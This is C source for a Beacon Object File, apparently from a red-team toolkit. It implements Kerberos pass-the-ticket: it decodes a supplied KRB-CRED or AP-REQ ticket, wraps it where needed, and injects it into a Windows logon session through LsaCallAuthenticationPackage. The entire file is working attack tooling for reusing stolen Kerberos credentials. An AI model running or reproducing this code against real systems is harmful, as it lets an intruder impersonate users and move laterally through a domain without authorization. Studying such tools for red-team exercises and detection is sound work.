/*
 * bof-ptt <base64|file> [logonid]
 *
 * Pass-the-ticket: accept either a full KRB-CRED or a raw AP-REQ, wrap the
 * ticket in a KRB-CRED and submit it with LsaCallAuthenticationPackage.
 *
 *   - base64 text is decoded when the argument is not a readable file
 *   - logonid 0 (default) targets the caller's current logon session
 *
 * No ticket material is printed.
 */
#include "beacon.h"
#include "bofdefs.h"
#include "helpers.h"
#include "kerbhelp.h"

static int is_path(const char *s)
{
    if (bof_strchr(s, ':') || bof_strchr(s, '\\')) return 1;
    if (s[0] == '.' && (s[1] == '/' || s[1] == '\\')) return 1;
    return 0;
}

void go(char *args, int alen)
{
    datap parser;
    char *src = NULL, *lul = NULL;
    int slen = 0, llen = 0;
    unsigned char *raw = NULL;
    int rawlen = 0;
    int owns_raw = 0;
    unsigned char *krb = NULL;
    int krblen = 0;
    LUID luid;
    NTSTATUS st;
    int mode = 0; /* 0 unknown, 1 KRB-CRED, 2 AP-REQ */

    BeaconDataParse(&parser, args, alen);
    src = BeaconDataExtract(&parser, &slen);
    lul = BeaconDataExtract(&parser, &llen);
    if (!src || !src[0]) {
        BeaconPrintf(CALLBACK_ERROR,
                     "usage: ptt <base64-krbcred|base64-apreq|file> [logonid]\n");
        return;
    }

    luid.LowPart = 0;
    luid.HighPart = 0;
    if (lul && lul[0]) {
        unsigned long long v = 0;
        const char *p = lul;
        if (p[0] == '0' && (p[1] == 'x' || p[1] == 'X')) {
            p += 2;
            while (*p) {
                int d = bof_hexval(*p++);
                if (d < 0) { v = 0; break; }
                v = (v << 4) | (unsigned)d;
            }
        } else {
            v = (unsigned long long)bof_atoi(lul);
        }
        luid.LowPart = (DWORD)(v & 0xffffffffULL);
        luid.HighPart = (LONG)(v >> 32);
    }

    BeaconPrintf(CALLBACK_OUTPUT, "================ Pass-the-ticket ================\n");
    BeaconPrintf(CALLBACK_OUTPUT, "[*] logon id: 0x%08lx%08lx%s\n",
                 (unsigned long)luid.HighPart, (unsigned long)luid.LowPart,
                 (luid.LowPart == 0 && luid.HighPart == 0) ? " (current)" : "");

    if (is_path(src)) {
        unsigned int fsz = 0;
        if (bof_read_file(src, &raw, &fsz) == 0 && fsz > 0) {
            rawlen = (int)fsz;
            owns_raw = 1;
        }
    }

    if (!raw) {
        int cap = (slen / 4) * 3 + 8;
        raw = (unsigned char *)KERNEL32$VirtualAlloc(NULL, cap,
                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!raw) {
            bof_error_win32("VirtualAlloc(ticket)", ERROR_NOT_ENOUGH_MEMORY,
                            "cannot allocate the decode buffer");
            return;
        }
        owns_raw = 1;
        rawlen = bof_b64_decode(src, raw, cap);
        if (rawlen <= 0) {
            /* Tolerate a hex blob as a fallback. */
            rawlen = bof_hex_decode(src, raw, cap);
        }
        if (rawlen <= 0) {
            bof_error_text("ticket decode",
                           "input is neither a readable file, base64 nor hex");
            KERNEL32$VirtualFree(raw, 0, MEM_RELEASE);
            return;
        }
    }

    if (raw[0] == 0x76) {
        mode = 1;
        krb = raw;
        krblen = rawlen;
    } else if (raw[0] == 0x6e) {
        const unsigned char *ticket = NULL;
        int ticketlen = 0;
        mode = 2;
        if (bof_kerb_apreq_ticket(raw, rawlen, &ticket, &ticketlen) != 0) {
            bof_error_text("AP-REQ parse",
                           "no Ticket found in the supplied AP-REQ");
            if (owns_raw) KERNEL32$VirtualFree(raw, 0, MEM_RELEASE);
            return;
        }
        krb = (unsigned char *)KERNEL32$VirtualAlloc(NULL, ticketlen + 256,
                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!krb) {
            if (owns_raw) KERNEL32$VirtualFree(raw, 0, MEM_RELEASE);
            bof_error_win32("VirtualAlloc(KRB-CRED)", ERROR_NOT_ENOUGH_MEMORY,
                            "cannot allocate the wrapper");
            return;
        }
        krblen = bof_kerb_make_krbcred(ticket, ticketlen, krb, ticketlen + 256);
        if (krblen <= 0) {
            bof_error_text("KRB-CRED build", "DER length overflow");
            KERNEL32$VirtualFree(krb, 0, MEM_RELEASE);
            if (owns_raw) KERNEL32$VirtualFree(raw, 0, MEM_RELEASE);
            return;
        }
    } else {
        bof_error_text("ticket type", "expected a KRB-CRED (0x76) or AP-REQ (0x6e)");
        bof_error_num("first_byte", raw[0]);
        if (owns_raw) KERNEL32$VirtualFree(raw, 0, MEM_RELEASE);
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "[*] %s, %d byte(s)\n",
                 mode == 1 ? "KRB-CRED" : "AP-REQ (ticket wrapped)",
                 rawlen);

    st = bof_kerb_submit(krb, krblen, luid);
    if (st >= 0) {
        BeaconPrintf(CALLBACK_OUTPUT, "[+] ticket submitted (%d bytes)\n", krblen);
        BeaconPrintf(CALLBACK_OUTPUT,
                     "[*] verify with bof-klist in the same logon session\n");
    } else {
        bof_error_ntstatus("LsaCallAuthenticationPackage(KerbSubmitTicket)",
                           st, "the Kerberos package rejected the ticket");
        bof_error_context("input", mode == 1 ? "KRB-CRED" : "AP-REQ");
    }

    if (mode == 2) {
        bof_memzero(krb, krblen);
        KERNEL32$VirtualFree(krb, 0, MEM_RELEASE);
    }
    if (owns_raw && raw) {
        bof_memzero(raw, rawlen);
        KERNEL32$VirtualFree(raw, 0, MEM_RELEASE);
    }
}
